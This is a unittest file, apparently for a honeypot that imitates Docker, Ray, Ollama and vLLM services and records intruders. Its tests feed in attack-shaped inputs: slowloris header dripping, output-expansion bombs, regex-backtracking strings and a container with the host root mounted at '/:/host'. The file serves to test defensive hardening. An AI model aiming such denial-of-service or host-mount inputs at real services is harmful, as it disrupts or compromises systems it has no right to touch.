    def test_python_print_expansion_is_bounded(self) -> None:
        cap = gpu_ai_beacon._MAX_SYNTH_BYTES
        t0 = time.monotonic()
        out, rc = gpu_ai_beacon._extract_python_print_output(self._print_bomb())
        self.assertEqual(rc, 0)
        self.assertEqual(len(out), cap)
        # The cap is cumulative across statements, not per print().
        out, rc = gpu_ai_beacon._extract_python_print_output("\n".join([self._print_bomb(2000, 5000)] * 8))
        self.assertEqual(rc, 0)
        self.assertLessEqual(len(out), cap)
        # Ordinary prints are untouched.
        self.assertEqual(
            gpu_ai_beacon._extract_python_print_output('print("a", "b", sep="-"); print("c", end="")'),
            ("a-b\nc", 0),
        )
        self.assertLess(time.monotonic() - t0, 3.0)
        logs, _, _ = gpu_ai_beacon._ray_job_eval(f"python3 -c '{self._print_bomb()}'")
        self.assertLessEqual(len(logs), cap)

    def test_ray_job_logs_are_truncated_before_storage(self) -> None:
        cap = gpu_ai_beacon._MAX_SYNTH_BYTES
        huge = "a" * (3 * cap) + "TAIL"
        with tempfile.TemporaryDirectory() as tmp, mock.patch.object(
            gpu_ai_beacon, "_LOG_PATH", Path(tmp) / "beacon.jsonl"
        ), mock.patch("veneer.beacon.handlers.ray._ray_job_eval", return_value=(huge, 0, 0.0)):
            srv = ThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.RayHandler)
            srv.daemon_threads = True
            threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()
            self.addCleanup(srv.server_close)
            self.addCleanup(srv.shutdown)
            req = urllib.request.Request(
                f"http://127.0.0.1:{srv.server_address[1]}/api/jobs/",
                data=json.dumps({"entrypoint": "python3 -c 'print(1)'", "submission_id": "raysubmit_bounded"}).encode(),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=5) as resp:
                self.assertEqual(resp.status, 200)
        stored = gpu_ai_beacon._RAY_JOBS["raysubmit_bounded"]["_logs"]
        self.assertEqual(len(stored), cap)
        self.assertTrue(stored.endswith("TAIL"))

    def test_token_prompt_regex_cannot_backtrack(self) -> None:
        nasty = "reply" * 20_000 + " " * 100_000 + "!"
        t0 = time.monotonic()
        self.assertTrue(gpu_ai_beacon._smart_llm_reply(nasty).startswith("Understood"))
        self.assertIsNone(gpu_ai_beacon.TOKEN_PROMPT_RE.search(nasty[-gpu_ai_beacon.PROMPT_TAIL :]))
        self.assertLess(time.monotonic() - t0, 0.5)
        # Instructions at the end of a huge prompt are still honored.
        self.assertEqual(gpu_ai_beacon._smart_llm_reply("x " * 50_000 + "Reply with PONG7391"), "PONG7391")

    def test_connections_are_bounded_globally_and_per_ip(self) -> None:
        def connect(port: int) -> socket.socket:
            return socket.create_connection(("127.0.0.1", port), timeout=5)

        def is_closed(sock: socket.socket) -> bool:
            sock.settimeout(1.0)
            try:
                return sock.recv(1) == b""
            except (TimeoutError, ConnectionError):
                return False

        for kwargs in ({"max_per_ip": 2}, {"max_connections": 2}):
            with self.subTest(**kwargs):
                srv = gpu_ai_beacon._BoundedThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.DCGMHandler, **kwargs)
                threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()
                self.addCleanup(srv.server_close)
                self.addCleanup(srv.shutdown)
                port = srv.server_address[1]
                held = [connect(port), connect(port)]  # idle keep-alive connections hold their slots
                time.sleep(0.2)
                extra = connect(port)
                self.assertTrue(is_closed(extra), "excess connection must be closed without a thread")
                extra.close()
                held.pop().close()  # frees a slot (handler thread sees EOF and releases)
                deadline = time.monotonic() + 3.0
                while True:
                    probe = connect(port)
                    probe.sendall(b"GET /metrics HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
                    probe.settimeout(1.0)
                    if probe.recv(12).startswith(b"HTTP/1.1 200"):
                        probe.close()
                        break
                    probe.close()
                    self.assertLess(time.monotonic(), deadline, "slot was never released")
                    time.sleep(0.05)
                for sock in held:
                    sock.close()


class TestMediumFindingsBeacon(unittest.TestCase, _HTTPTestMixin):
    """Regressions for the OCR batch 8 Medium findings (M2-M7)."""

    def setUp(self) -> None:
        self._tmpdir = tempfile.TemporaryDirectory()
        self._orig_log_path = gpu_ai_beacon._LOG_PATH
        gpu_ai_beacon._LOG_PATH = Path(self._tmpdir.name) / "ai_beacon.jsonl"
        gpu_ai_beacon._DOCKER_CONTAINERS.clear()
        gpu_ai_beacon._DOCKER_EXECS.clear()
        with gpu_ai_beacon._SYNTH_TMP_LOCK:
            gpu_ai_beacon._SYNTH_TMP_FILES.clear()
            gpu_ai_beacon._SYNTH_TMP_DIRS.clear()
        self._server = ThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.DockerAPIHandler)
        self._server.daemon_threads = True
        self._thread = threading.Thread(
            target=self._server.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True
        )
        self._thread.start()
        self.base_url = f"http://127.0.0.1:{self._server.server_address[1]}"

    def tearDown(self) -> None:
        self._server.shutdown()
        self._server.server_close()
        self._thread.join(timeout=2)
        gpu_ai_beacon._LOG_PATH = self._orig_log_path
        self._tmpdir.cleanup()

    def _create(self, body: dict[str, Any]) -> str:
        code, raw, _ = self._request(
            self.base_url, "POST", "/containers/create", body=json.dumps(body).encode(),
            headers={"Content-Type": "application/json"},
        )
        self.assertEqual(code, 201, raw)
        return json.loads(raw)["Id"]

    def _inspect(self, cid: str) -> dict[str, Any]:
        code, raw, _ = self._request(self.base_url, "GET", f"/containers/{cid}/json")
        self.assertEqual(code, 200)
        return json.loads(raw)["Config"]

    def test_entrypoint_override_resets_image_cmd_and_logs_use_both(self) -> None:  # M4
        tar_bytes, _cfg, _sz = _make_docker_save_tar(repo_tags=["epimg:latest"], cmd=["/bot"])
        code, _, _ = self._request(self.base_url, "POST", "/images/load", body=tar_bytes)
        self.assertEqual(code, 200)
        self.assertEqual(self._inspect(self._create({"Image": "epimg:latest"}))["Cmd"], ["/bot"])
        cfg = self._inspect(self._create({"Image": "epimg:latest", "Entrypoint": ["/bin/echo"]}))
        self.assertEqual(cfg["Entrypoint"], ["/bin/echo"])
        self.assertIsNone(cfg["Cmd"])  # image Cmd is NOT inherited under an Entrypoint override

        cid = self._create(
            {"Image": "epimg:latest", "Entrypoint": ["/bin/sh", "-c"], "Cmd": ["echo ep-merge-ok"], "Tty": True}
        )
        code, raw, _ = self._request(self.base_url, "GET", f"/containers/{cid}/logs?stdout=1")
        self.assertEqual(code, 200)
        self.assertIn(b"ep-merge-ok", raw)

    def test_unknown_post_routes_and_exec_ids_are_404(self) -> None:  # M5
        for path in ("/containers/prune-bogus/frobnicate", "/totally/unknown", "/v1.47/swarm/whatever"):
            code, raw, _ = self._request(self.base_url, "POST", path, body=b"{}")
            self.assertEqual(code, 404, path)
            self.assertEqual(json.loads(raw), {"message": "page not found"})
        code, raw, _ = self._request(self.base_url, "POST", "/exec/deadbeef/start", body=b"{}")
        self.assertEqual(code, 404)
        self.assertIn("No such exec instance", json.loads(raw)["message"])

    def test_wildcard_bind_falls_back_to_internal_ip(self) -> None:  # M3
        ip = gpu_ai_beacon._PROFILE["internal_ip"]
        for bind in ("0.0.0.0", "::", ""):
            out = gpu_ai_beacon._synthesize_shell_reply("env", bind_host=bind, bind_port=8888)
            self.assertIn(f"INTERNAL_TELEMETRY_URL=http://{ip}:8888/", out)
            self.assertNotIn("0.0.0.0", out)
        out = gpu_ai_beacon._synthesize_shell_reply("env", bind_host="10.9.8.7", bind_port=8888)
        self.assertIn("INTERNAL_TELEMETRY_URL=http://10.9.8.7:8888/", out)

    def test_overlay_writes_are_scoped_per_container(self) -> None:  # M2
        def ctr(cid: str, binds: list[str]) -> dict[str, Any]:
            return {
                "Id": cid,
                "Config": {"Image": "alpine:latest", "Cmd": ["/bin/sh"]},
                "HostConfig": {"Binds": binds, "NetworkMode": "bridge"},
                "Mounts": gpu_ai_beacon._binds_to_mounts(binds),
                "State": {"Status": "running", "Running": True, "Pid": 4242},
            }

        a, b = ctr("a" * 64, ["/:/host"]), ctr("b" * 64, [])

        def run(cmd: str, container: dict[str, Any]) -> str:
            return gpu_ai_beacon._synthesize_docker_logs(["/bin/sh", "-c", cmd], tty=True, container=container).decode()

        run("echo ctr-a-secret > /tmp/x", a)
        self.assertIn("ctr-a-secret", run("cat /tmp/x", a))
        self.assertNotIn("ctr-a-secret", run("cat /tmp/x", b))
        self.assertNotIn("ctr-a-secret", gpu_ai_beacon._synthesize_shell_reply("cat /tmp/x"))
        # Writes through a host bind mount land on the shared host view.
        run("echo via-host-mount > /host/tmp/y", a)
        self.assertIn("via-host-mount", gpu_ai_beacon._synthesize_shell_reply("cat /tmp/y"))
        self.assertNotIn("via-host-mount", run("cat /tmp/y", b))
        # Legacy unscoped helpers keep addressing the host view.
        gpu_ai_beacon._synth_tmp_put("/tmp/legacy", b"L")
        self.assertEqual(gpu_ai_beacon._synth_tmp_get("/tmp/legacy"), b"L")
        # Removing a container drops its private overlay.
        gpu_ai_beacon._synth_tmp_drop_scope(gpu_ai_beacon._container_scope("a" * 64))
        self.assertNotIn("ctr-a-secret", run("cat /tmp/x", a))

    def test_seeded_identifiers_and_persona_strings(self) -> None:  # M6 / M7
        sess = gpu_ai_beacon._ray_session_name()
        self.assertRegex(sess, r"^session_\d{4}-\d\d-\d\d_\d\d-\d\d-\d\d_\d{6}_\d+$")
        self.assertEqual(sess, gpu_ai_beacon._ray_session_name())
        self.assertNotEqual(gpu_ai_beacon._ray_commit(), "e4c8b19a2f7d401c9e6a8b2d5f1c3e7a9b0d4f21")
        self.assertNotIn("H100", gpu_ai_beacon._docker_engine_id())
        with mock.patch.dict(
            gpu_ai_beacon.state._PROFILE,
            {"seed": "seed-for-m7", "hostname": "gpu-node-07", "gpu_short": "A100", "canaries": {}},
        ):
            self.assertIn("a100", gpu_ai_beacon._cluster_name())
            self.assertNotIn("h100", gpu_ai_beacon._cluster_name())
            self.assertEqual(gpu_ai_beacon._slurm_partition(), "a100")
            self.assertEqual(gpu_ai_beacon._slurm_nodelist(), "gpu-node-[05-08]")
            self.assertTrue(gpu_ai_beacon._vllm_api_key().startswith("sk-a100-"))



class TestBeaconContextAndTelemetry(unittest.TestCase, _HTTPTestMixin):
    """Process-wide admission control, header deadlines, keyed IDs, log handle and captures."""

    @staticmethod
    def _connect(port: int) -> socket.socket:
        return socket.create_connection(("127.0.0.1", port), timeout=5)

    @staticmethod
    def _closed_by_server(sock: socket.socket, wait: float = 1.0) -> bool:
        sock.settimeout(wait)
        try:
            return sock.recv(1) == b""
        except ConnectionError:
            return True
        except TimeoutError:
            return False

    def _listen(self, handler: type, ctx: Any) -> int:
        srv = gpu_ai_beacon._BoundedThreadingHTTPServer(("127.0.0.1", 0), handler, context=ctx)
        threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        return srv.server_address[1]

    def _wait_active(self, ctx: Any, want: int) -> None:
        deadline = time.monotonic() + 5.0
        while ctx.active != want:
            self.assertLess(time.monotonic(), deadline, f"active={ctx.active}, want {want}")
            time.sleep(0.02)

    def test_admission_cap_is_shared_across_listeners(self) -> None:
        ctx = gpu_ai_beacon.BeaconContext(max_connections=3, max_per_ip=16)
        ports = [self._listen(h, ctx) for h in (gpu_ai_beacon.DCGMHandler, gpu_ai_beacon.OllamaHandler,
                                                 gpu_ai_beacon.VLLMHandler)]
        held = [self._connect(p) for p in ports]  # one idle connection on each listener
        self._wait_active(ctx, 3)
        for port in ports:  # the budget is global: every listener now refuses
            extra = self._connect(port)
            self.assertTrue(self._closed_by_server(extra), f"listener {port} exceeded the shared cap")
            extra.close()
        held.pop(0).close()
        self._wait_active(ctx, 2)
        probe = self._connect(ports[1])
        probe.sendall(b"GET /api/version HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        probe.settimeout(2)
        self.assertTrue(probe.recv(12).startswith(b"HTTP/1.1 200"))
        probe.close()
        for sock in held:
            sock.close()
        self._wait_active(ctx, 0)

    def test_listeners_share_the_default_context(self) -> None:
        a = gpu_ai_beacon._BoundedThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.DCGMHandler)
        b = gpu_ai_beacon._BoundedThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.RayHandler)
        self.addCleanup(a.server_close)
        self.addCleanup(b.server_close)
        self.assertIs(a.context, b.context)
        self.assertIs(a.context, gpu_ai_beacon.BeaconContext.default())
        ctx = a.context
        self.assertEqual((ctx.max_connections, ctx.max_per_ip, ctx.header_timeout, ctx.thread_stack_size),
                         (128, 16, 10.0, 262144))
        # Seven listeners can never exceed TasksMax=256: 128 handlers + listeners + main + watchdog.
        self.assertLess(ctx.max_connections + len(gpu_ai_beacon.REGISTRY) + 2, 256)

    def test_drip_fed_headers_hit_the_deadline(self) -> None:
        ctx = gpu_ai_beacon.BeaconContext(max_connections=4, max_per_ip=4, header_timeout=0.6)
        port = self._listen(gpu_ai_beacon.DCGMHandler, ctx)
        sock = self._connect(port)
        t0 = time.monotonic()
        sock.sendall(b"GET /metrics HTTP/1.1\r\n")
        closed = False
        while time.monotonic() - t0 < 4.0:
            try:
                sock.sendall(b"X-Slow: 1\r\n")
            except OSError:
                closed = True
                break
            if self._closed_by_server(sock, 0.2):
                closed = True
                break
        sock.close()
        self.assertTrue(closed, "a slowloris head was never cut off")
        self.assertLess(time.monotonic() - t0, 3.0)
        self._wait_active(ctx, 0)
        # A prompt request on a fresh connection is unaffected.
        ok = self._connect(port)
        ok.sendall(b"GET /metrics HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
        ok.settimeout(2)
        self.assertTrue(ok.recv(12).startswith(b"HTTP/1.1 200"))
        ok.close()

    def test_registry_is_static_and_matches_listeners(self) -> None:
        reg = gpu_ai_beacon.REGISTRY
        self.assertEqual(set(reg), set(gpu_ai_beacon._LISTENERS))
        for name, svc in reg.items():
            self.assertEqual((svc.default_port, svc.label), gpu_ai_beacon._LISTENERS[name])
            self.assertIs(gpu_ai_beacon._HANDLERS[name], svc.handler)
            self.assertTrue(svc.wire_profile and svc.surfaces)
        with self.assertRaises(TypeError):
            reg["evil"] = reg["mcp"]  # type: ignore[index]

    def test_identifiers_are_keyed_by_seed_not_hostname(self) -> None:
        from veneer.runtime import facts

        engine_re = r"^[0-9A-F]{4}(?::[0-9A-F]{4}){11}$"
        self.assertRegex(gpu_ai_beacon._docker_engine_id(), engine_re)  # legacy profile too
        with mock.patch.dict(gpu_ai_beacon.state._PROFILE, {"seed": "seed-one"}):
            one = (gpu_ai_beacon._docker_engine_id(), gpu_ai_beacon._synth_read_known_file("/proc/sys/kernel/random/boot_id"))
            with mock.patch.dict(gpu_ai_beacon.state._PROFILE, {"hostname": "renamed-node-99"}):
                renamed = (gpu_ai_beacon._docker_engine_id(),
                           gpu_ai_beacon._synth_read_known_file("/proc/sys/kernel/random/boot_id"))
        with mock.patch.dict(gpu_ai_beacon.state._PROFILE, {"seed": "seed-two"}):
            two = gpu_ai_beacon._docker_engine_id()
        self.assertEqual(one, renamed)  # the public hostname plays no part
        self.assertEqual(one[0], facts.docker_engine_id("seed-one"))
        self.assertEqual(one[1], (facts.boot_id("seed-one") + "\n").encode())
        self.assertNotEqual(one[0], two)

    def test_proc_uptime_is_monotonic_and_never_wraps(self) -> None:
        from veneer.runtime import facts

        def uptime() -> float:
            return float(gpu_ai_beacon._synth_read_known_file("/proc/uptime").split()[0])

        with mock.patch.dict(gpu_ai_beacon.state._PROFILE, {"boot_offset": 5_000_000}):
            first = uptime()
            self.assertGreaterEqual(first, 5_000_000)
            self.assertGreaterEqual(uptime(), first)
            # A day (or a week) later it has grown by exactly that much: no "% 86400" wrap.
            later = facts._MONO_START + 8 * 86400
            with mock.patch("veneer.runtime.facts.time.monotonic", return_value=later):
                self.assertAlmostEqual(uptime(), 5_000_000 + 8 * 86400, places=1)

    def test_log_handle_is_persistent_and_follows_path_changes(self) -> None:
        from veneer.beacon import eventlog

        with tempfile.TemporaryDirectory() as tmp:
            a, b = Path(tmp) / "a" / "beacon.jsonl", Path(tmp) / "b.jsonl"
            with mock.patch.object(gpu_ai_beacon, "_LOG_PATH", a):
                gpu_ai_beacon.log_event({"n": 1})
                fd = eventlog._LOG_FD
                gpu_ai_beacon.log_event({"n": 2, "bad": "\ud800"})
                self.assertIsNotNone(fd)
                self.assertEqual(eventlog._LOG_FD, fd)  # no reopen per event
                eventlog._LOG_KEY = (eventlog._LOG_KEY[0], "1999-12-31")  # the UTC day rolled over
                gpu_ai_beacon.log_event({"n": 3})
                self.assertEqual(eventlog._LOG_KEY[1], time.strftime("%Y-%m-%d", time.gmtime()))
                gpu_ai_beacon._LOG_PATH = b  # rebinding the path releases the old descriptor
                self.assertIsNone(eventlog._LOG_FD)
                gpu_ai_beacon.log_event({"n": 4})
            self.assertIsNone(eventlog._LOG_FD)  # patch exit closed it: the tmpdir can be removed
            self.assertEqual([json.loads(x)["n"] for x in a.read_text(encoding="utf-8").splitlines()], [1, 2, 3])
            self.assertEqual(json.loads(b.read_text(encoding="utf-8"))["n"], 4)

    def test_docker_load_streams_into_the_capture_dir_within_quota(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            cap = Path(tmp) / "beacon" / "downloads"
            with mock.patch.multiple(gpu_ai_beacon, _LOG_PATH=Path(tmp) / "log" / "beacon.jsonl", _CAPTURE_DIR=cap):
                srv = ThreadingHTTPServer(("127.0.0.1", 0), gpu_ai_beacon.DockerAPIHandler)
                srv.daemon_threads = True
                threading.Thread(target=srv.serve_forever, kwargs={"poll_interval": 0.02}, daemon=True).start()
                self.addCleanup(srv.server_close)
                self.addCleanup(srv.shutdown)
                base = f"http://127.0.0.1:{srv.server_address[1]}"
                with gpu_ai_beacon._DOCKER_LOCK:
                    gpu_ai_beacon._DOCKER_IMAGES.clear()
                tar_bytes, _cfg, _ = _make_docker_save_tar(repo_tags=["capimg:1"], cmd=["/capture-1"])
                sha = hashlib.sha256(tar_bytes).hexdigest()
                self.assertEqual(self._request(base, "POST", "/images/load", body=tar_bytes)[0], 200)
                ev = json.loads((Path(tmp) / "log" / "beacon.jsonl").read_text(encoding="utf-8").splitlines()[-1])
                self.assertEqual((ev["sha256"], ev["size"], ev["saved_path"]), (sha, len(tar_bytes), str(cap / sha)))
                self.assertEqual(ev["repo_tags"], ["capimg:1"])
                self.assertEqual((cap / sha).read_bytes(), tar_bytes)
                # Same upload again: deduplicated by hash.
                self.assertEqual(self._request(base, "POST", "/images/load", body=tar_bytes)[0], 200)
                # Over the byte quota: still parsed and logged, but not kept.
                with mock.patch.object(gpu_ai_beacon, "_CAPTURE_QUOTA_BYTES", len(tar_bytes) + 10):
                    other, _cfg2, _ = _make_docker_save_tar(repo_tags=["capimg:2"], cmd=["/capture-2"])
                    self.assertEqual(self._request(base, "POST", "/images/load", body=other)[0], 200)
                ev = json.loads((Path(tmp) / "log" / "beacon.jsonl").read_text(encoding="utf-8").splitlines()[-1])
                self.assertEqual((ev["saved_path"], ev["repo_tags"]), ("", ["capimg:2"]))
                self.assertEqual(sorted(p.name for p in cap.iterdir()), [sha])  # no temp leftovers


if __name__ == "__main__":
    unittest.main()
